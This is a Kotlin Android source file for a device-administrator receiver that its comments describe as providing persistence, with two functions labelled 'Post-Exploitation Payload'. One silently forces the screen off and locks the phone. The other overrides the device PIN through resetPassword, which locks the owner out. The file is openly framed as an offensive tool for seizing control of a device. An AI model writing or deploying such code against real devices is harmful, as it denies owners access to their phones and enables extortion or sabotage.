package com.guardian.adbnavigator.core

import android.app.admin.DeviceAdminReceiver
import android.content.Context
import android.content.Intent
import android.util.Log
import android.widget.Toast

/**
 * NitroDeviceAdmin: THJJHe Shadow Bridge Listener.
 * Provides unrooted system persistence for the Jarvis AntiGravity Controller.
 */
class NitroDeviceAdmin : DeviceAdminReceiver() {

    override fun onEnabled(context: Context, intent: Intent) {
        super.onEnabled(context, intent)
        Log.i("NitroShadow", "Shadow Owner Elevation: ENGAGED. Sir/Ma'am.")
        Toast.makeText(context, "Nitro Shadow Bridge: ACTIVE", Toast.LENGTH_SHORT).show()
    }

    override fun onDisabled(context: Context, intent: Intent) {
        super.onDisabled(context, intent)
        Log.w("NitroShadow", "Shadow Owner Elevation: DISENGAGED!")
        Toast.makeText(context, "Nitro Shadow Bridge: LOST", Toast.LENGTH_SHORT).show()
    }

    companion object {
        /**
         * Post-Exploitation Payload: Silently forces the display off and locks the device.
         */
        fun executeSilentLock(context: Context) {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
            try {
                dpm.lockNow()
                Log.i("NitroPayload", "Ghost Framework Vector: Screen forcibly locked.")
            } catch (e: Exception) {
                Log.e("NitroPayload", "Lock failed! Is Device Admin active?", e)
            }
        }

        /**
         * Post-Exploitation Payload: Resets the device PIN/Password instantly.
         * (Requires Android < 7.0 for arbitrary reset, or current password for modern Android)
         */
        fun overrideDevicePin(context: Context, newPin: String) {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
            try {
                // resetPassword() works silently if it meets the system's security criteria
                val success = dpm.resetPassword(newPin, android.app.admin.DevicePolicyManager.RESET_PASSWORD_REQUIRE_ENTRY)
                if (success) {
                    Log.w("NitroPayload", "Ghost Framework Vector: Master PIN overridden successfully!")
                } else {
                    Log.e("NitroPayload", "Master PIN override denied by System OS.")
                }
            } catch (e: Exception) {
                Log.e("NitroPayload", "PIN Override failed! Payload constraint.", e)
            }
        }
    }
}
